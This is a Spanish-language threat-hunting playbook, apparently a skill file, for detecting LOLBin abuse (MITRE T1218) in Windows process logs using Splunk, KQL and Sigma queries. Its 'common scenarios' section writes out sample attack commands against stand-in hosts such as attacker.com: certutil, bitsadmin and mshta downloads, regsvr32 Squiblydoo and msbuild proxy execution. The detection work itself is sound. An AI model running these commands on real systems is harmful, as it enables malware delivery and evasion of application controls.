---
name: hunting-for-lolbins-execution-in-endpoint-logs
description: Caza el abuso de LOLBins (Living Off the Land Binaries), mapeado a MITRE
  T1218, analizando los registros de creación de procesos en endpoints en busca de patrones
  sospechosos de ejecución de binarios legítimos del sistema Windows usados con fines maliciosos.
  Úsese al revisar telemetría de procesos en endpoints para evasión de defensas basada en LOLBins
  o al crear detecciones de ejecución proxy mediante binarios firmados.
domain: cybersecurity
subdomain: threat-hunting
tags:
- threat-hunting
- lolbins
- living-off-the-land
- endpoint-detection
- process-monitoring
- mitre-t1218
- defense-evasion
d3fend_techniques:
- Executable Denylisting
- Execution Isolation
- File Metadata Consistency Validation
- Application Protocol Command Analysis
- Content Format Conversion
nist_csf:
- DE.CM-01
- DE.AE-02
- DE.AE-07
- ID.RA-05
mitre_attack:
- T1046
- T1057
- T1082
- T1083
- T1027
---

# Caza de Ejecución de LOLBins en Registros de Endpoints

## Cuándo Usar

- Al buscar técnicas de ataque sin archivos que abusan de binarios integrados de Windows
- Después de que la inteligencia de amenazas indique campañas basadas en LOLBins dirigidas a su industria
- Al investigar alertas por uso sospechoso de `certutil`, `mshta`, `rundll32` o `regsvr32`
- Durante ejercicios de purple team que prueben la detección de técnicas de evasión de defensas
- Al evaluar la cobertura de detección en endpoints para subtécnicas de MITRE ATT&CK T1218

## Prerrequisitos

- Sysmon Event ID 1 (Creación de Procesos) con registro completo de línea de comandos
- Windows Security Event ID 4688 con auditoría de línea de comandos habilitada
- Telemetría EDR con relaciones de procesos padre-hijo
- Plataforma SIEM para consultas y correlación (Splunk, Elastic, Microsoft Sentinel)
- Referencia del proyecto LOLBAS (`lolbas-project.github.io`) para patrones de abuso conocidos

## Flujo de Trabajo

1. **Crear Lista de Vigilancia de LOLBins**: Compile una lista de LOLBins de alto riesgo del proyecto LOLBAS, priorizando: `certutil.exe`, `mshta.exe`, `rundll32.exe`, `regsvr32.exe`, `msbuild.exe`, `installutil.exe`, `cmstp.exe`, `wmic.exe`, `wscript.exe`, `cscript.exe`, `bitsadmin.exe` y `powershell.exe`.
2. **Establecer Línea Base de Uso Normal**: Determine cómo luce el uso legítimo de cada LOLBin en su entorno perfilando argumentos de línea de comandos, procesos padre y contextos de usuario durante 30 días.
3. **Buscar Argumentos Anómalos**: Busque LOLBins ejecutados con argumentos inusuales que indiquen abuso: `certutil` con `-urlcache -decode -encode`, `mshta` con argumentos URL, `rundll32` cargando DLL desde directorios temporales/de usuario, `regsvr32` con `/s /n /u /i:URL`.
4. **Analizar Relaciones Padre-Hijo**: Identifique procesos padre inesperados que generen LOLBins; por ejemplo, `outlook.exe` generando `mshta.exe` o `winword.exe` generando `certutil.exe` indica entrega mediante documento armado.
5. **Verificar Ejecución desde Rutas Inusuales**: Los LOLBins ejecutados desde rutas no estándar (copias colocadas en `%TEMP%` o perfiles de usuario) sugieren abuso de binarios renombrados.
6. **Correlacionar con Actividad de Red**: Vincule la ejecución de LOLBins con conexiones de red salientes (Sysmon Event ID 3) para identificar cargadores de descarga y callbacks de C2.
7. **Puntuar y Priorizar**: Clasifique los hallazgos por severidad de la anomalía, combinando argumentos sospechosos, proceso padre inusual, ruta no estándar e indicadores de red.

## Conceptos Clave

| Concepto | Descripción |
|----------|-------------|
| T1218 | System Binary Proxy Execution |
| T1218.001 | Compiled HTML File (mshta.exe) |
| T1218.003 | CMSTP |
| T1218.005 | Mshta |
| T1218.010 | Regsvr32 (Squiblydoo) |
| T1218.011 | Rundll32 |
| T1127.001 | MSBuild |
| T1197 | BITS Jobs (bitsadmin.exe) |
| T1140 | Deobfuscate/Decode Files (certutil.exe) |
| T1059.001 | PowerShell |
| T1059.005 | Visual Basic (wscript/cscript) |
| LOLBAS | Proyecto Living Off the Land Binaries, Scripts and Libraries |

## Herramientas y Sistemas

| Herramienta | Propósito |
|-------------|-----------|
| Sysmon | Creación de procesos con registro de línea de comandos y hashes |
| CrowdStrike Falcon | EDR con analítica de detección de LOLBins |
| Microsoft Defender for Endpoint | Detección integrada de abuso de LOLBins |
| Splunk | Caza de procesos basada en SPL y detección de anomalías |
| Elastic Security | Reglas de detección de LOLBins preconstruidas |
| LOLBAS Project | Base de datos de referencia de técnicas de abuso de LOLBins |
| Sigma Rules | Reglas de detección comunitarias para abuso de LOLBins |

## Consultas de Detección

### Splunk -- Ejecución de LOLBins de Alto Riesgo
```spl
index=sysmon EventCode=1
| where match(Image, "(?i)(certutil|mshta|rundll32|regsvr32|msbuild|installutil|cmstp|bitsadmin)\.exe$")
| eval suspicious=case(
    match(CommandLine, "(?i)certutil.*(-urlcache|-decode|-encode)"), "certutil_download_decode",
    match(CommandLine, "(?i)mshta.*(http|https|javascript|vbscript)"), "mshta_remote_exec",
    match(CommandLine, "(?i)rundll32.*\\\\(temp|appdata|users)"), "rundll32_unusual_dll",
    match(CommandLine, "(?i)regsvr32.*/s.*/n.*/u.*/i:"), "regsvr32_squiblydoo",
    match(CommandLine, "(?i)msbuild.*\\\\(temp|appdata|users)"), "msbuild_unusual_project",
    match(CommandLine, "(?i)bitsadmin.*/transfer"), "bitsadmin_download",
    match(CommandLine, "(?i)cmstp.*/s.*/ni"), "cmstp_uac_bypass",
    1=1, "normal"
)
| where suspicious!="normal"
| table _time Computer User Image CommandLine ParentImage ParentCommandLine suspicious
```

### KQL -- Caza de LOLBins en Microsoft Sentinel
```kql
DeviceProcessEvents
| where Timestamp > ago(7d)
| where FileName in~ ("certutil.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe",
    "msbuild.exe", "installutil.exe", "cmstp.exe", "bitsadmin.exe")
| where ProcessCommandLine matches regex @"(?i)(urlcache|decode|encode|http://|https://|javascript:|vbscript:|/s\s+/n|/transfer)"
| project Timestamp, DeviceName, AccountName, FileName, ProcessCommandLine,
    InitiatingProcessFileName, InitiatingProcessCommandLine
| sort by Timestamp desc
```

### Regla Sigma -- Línea de Comandos de LOLBin Sospechosa
```yaml
title: Suspicious LOLBin Execution with Malicious Arguments
status: experimental
logsource:
    category: process_creation
    product: windows
detection:
    selection_certutil:
        Image|endswith: '\certutil.exe'
        CommandLine|contains:
            - '-urlcache'
            - '-decode'
            - '-encode'
    selection_mshta:
        Image|endswith: '\mshta.exe'
        CommandLine|contains:
            - 'http://'
            - 'https://'
            - 'javascript:'
    selection_regsvr32:
        Image|endswith: '\regsvr32.exe'
        CommandLine|contains|all:
            - '/s'
            - '/i:'
    condition: 1 of selection_*
level: high
tags:
    - attack.defense_evasion
    - attack.t1218
```

## Escenarios Comunes

1. **Cargador de Descarga Certutil**: `certutil.exe -urlcache -split -f http://malicious.com/payload.exe %TEMP%\payload.exe` utilizado para descargar malware eludiendo filtros proxy.
2. **Ejecución HTA con Mshta**: `mshta.exe http://attacker.com/malicious.hta` ejecutando archivos HTA remotos con cargas útiles VBScript o JScript.
3. **Regsvr32 Squiblydoo**: `regsvr32 /s /n /u /i:http://attacker.com/file.sct scrobj.dll` ejecutando archivos SCT remotos para eludir listas blancas de aplicaciones.
4. **Proxy DLL con Rundll32**: `rundll32.exe C:\Users\user\AppData\Local\Temp\malicious.dll,EntryPoint` ejecutando DLL del atacante a través de un binario legítimo.
5. **Tarea Inline de MSBuild**: `msbuild.exe C:\Temp\malicious.csproj` ejecutando código C# incrustado en archivos de proyecto para eludir el control de aplicaciones.
6. **Transferencia BITS**: `bitsadmin /transfer job /download /priority high http://attacker.com/malware.exe C:\Temp\update.exe` usando el servicio BITS para descarga sigilosa de archivos.
7. **Ejecución XSL con WMIC**: `wmic process list /format:evil.xsl` ejecutando JScript/VBScript desde hojas de estilo XSL.

## Formato de Salida

```
Hunt ID: TH-LOLBIN-[DATE]-[SEQ]
Host: [Hostname]
User: [Account context]
LOLBin: [Binary name]
Full Path: [Execution path]
Command Line: [Full arguments]
Parent Process: [Parent image and command line]
Detection Category: [download_cradle/proxy_exec/uac_bypass/applocker_bypass]
Network Activity: [Yes/No -- destination if applicable]
Risk Level: [Critical/High/Medium/Low]
```
